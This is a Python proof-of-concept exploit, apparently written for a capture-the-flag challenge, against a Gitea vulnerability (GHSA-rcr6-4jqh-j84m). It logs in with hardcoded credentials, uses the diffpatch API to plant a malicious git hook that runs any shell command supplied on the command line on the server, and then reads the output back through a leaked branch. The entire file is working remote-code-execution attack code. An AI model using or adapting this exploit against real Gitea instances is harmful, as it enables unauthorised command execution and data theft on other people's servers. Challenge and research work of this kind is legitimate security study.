#!/usr/bin/env python3
"""Small, challenge-scoped PoC for Gitea GHSA-rcr6-4jqh-j84m."""
from __future__ import annotations

import base64
import hashlib
import json
import os
import shlex
import subprocess
import sys
import tempfile
import urllib.error
import urllib.request
from pathlib import Path


BASE = "https://gitea-the-three-ways-flow-85c0d6045ce60101-global.challs.brunnerne.xyz"
USER = "brunner_dev"
REPO = os.environ.get("GITEA_REPO", "flow-poc-8250")
PASSWORD = os.environ.get("GITEA_PASSWORD", "dev_go_brr")
LEAK_REF = os.environ.get("GITEA_LEAK_REF", "output-8250")
COMMAND = sys.argv[1] if len(sys.argv) > 1 else "id; uname -a; pwd; ls -la /"
AUTH = base64.b64encode(f"{USER}:{PASSWORD}".encode()).decode()


def api(method: str, path: str, body: dict | None = None):
    raw = None if body is None else json.dumps(body, separators=(",", ":")).encode()
    req = urllib.request.Request(
        BASE + path,
        data=raw,
        method=method,
        headers={
            "Accept": "application/json",
            "Authorization": f"Basic {AUTH}",
            "Content-Type": "application/json",
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=30) as response:
            data = response.read()
            return response.status, json.loads(data) if data else None
    except urllib.error.HTTPError as error:
        detail = error.read().decode(errors="replace")
        raise RuntimeError(f"{method} {path} -> HTTP {error.code}: {detail}") from error


def blob_oid(data: bytes) -> str:
    return hashlib.sha1(f"blob {len(data)}\0".encode() + data).hexdigest()


def hook(command: str) -> bytes:
    qcmd = shlex.quote(command)
    qref = shlex.quote(f"refs/heads/{LEAK_REF}")
    return (
        "#!/bin/sh\n"
        "git_dir=$(git rev-parse --absolute-git-dir) || exit 1\n"
        "origin_objects=$(sed -n \"1p\" \"$git_dir/objects/info/alternates\") || exit 2\n"
        "case \"$origin_objects\" in /*) ;; *) origin_objects=\"$git_dir/objects/$origin_objects\" ;; esac\n"
        "origin_git=${origin_objects%/objects}\n"
        "[ \"$origin_git\" != \"$origin_objects\" ] || exit 3\n"
        f"output_blob=$({{ /bin/sh -c {qcmd}; status=$?; printf '\\n[exit-status=%s]\\n' \"$status\"; }} 2>&1 | git --git-dir=\"$origin_git\" hash-object -w --stdin) || exit 4\n"
        "tree=$(printf \"100644 blob %s\\toutput\\n\" \"$output_blob\" | git --git-dir=\"$origin_git\" mktree) || exit 5\n"
        "commit=$(printf \"command output\\n\" | GIT_AUTHOR_NAME=poc GIT_AUTHOR_EMAIL=poc@example.invalid GIT_COMMITTER_NAME=poc GIT_COMMITTER_EMAIL=poc@example.invalid git --git-dir=\"$origin_git\" commit-tree \"$tree\") || exit 6\n"
        f"git --git-dir=\"$origin_git\" update-ref {qref} \"$commit\" || exit 7\n"
        "exit 0\n"
    ).encode()


def patch_for(data: bytes) -> str:
    header = (
        "diff --git a/hooks/post-index-change b/hooks/post-index-change\n"
        "new file mode 100755\n"
        f"index {'0' * 40}..{blob_oid(data)}\n"
        "--- /dev/null\n"
        "+++ b/hooks/post-index-change\n"
        f"@@ -0,0 +1,{data.count(bytes([10]))} @@\n"
    ).encode()
    return (header + b"".join(b"+" + line for line in data.splitlines(keepends=True))).decode()


def main() -> None:
    status, account = api("GET", "/api/v1/user")
    print(f"[+] authenticated: {status} {account['login']}")
    payload = {"content": patch_for(hook(COMMAND)), "message": "flow poc", "branch": "main", "new_branch": "main", "sha": "0" * 40}
    endpoint = f"/api/v1/repos/{USER}/{REPO}/diffpatch"
    for cycle in (1, 2):
        status, result = api("POST", endpoint, payload)
        print(f"[+] diffpatch {cycle}/2: HTTP {status}, commit={result['commit']['sha'][:12]}")

    with tempfile.TemporaryDirectory(prefix="gitea-flow-fetch-") as directory:
        bare = Path(directory) / "fetch.git"
        subprocess.run(["git", "init", "--bare", "--quiet", str(bare)], check=True)
        remote = f"{BASE}/{USER}/{REPO}.git"
        subprocess.run(
            ["git", "-C", str(bare), "-c", f"http.extraHeader=Authorization: Basic {AUTH}", "fetch", "--quiet", remote, f"refs/heads/{LEAK_REF}"],
            check=True,
        )
        output = subprocess.check_output(["git", "-C", str(bare), "show", "FETCH_HEAD:output"], text=True)
        print("--- command output ---")
        print(output, end="" if output.endswith("\n") else "\n")
        print("--- end ---")


if __name__ == "__main__":
    main()
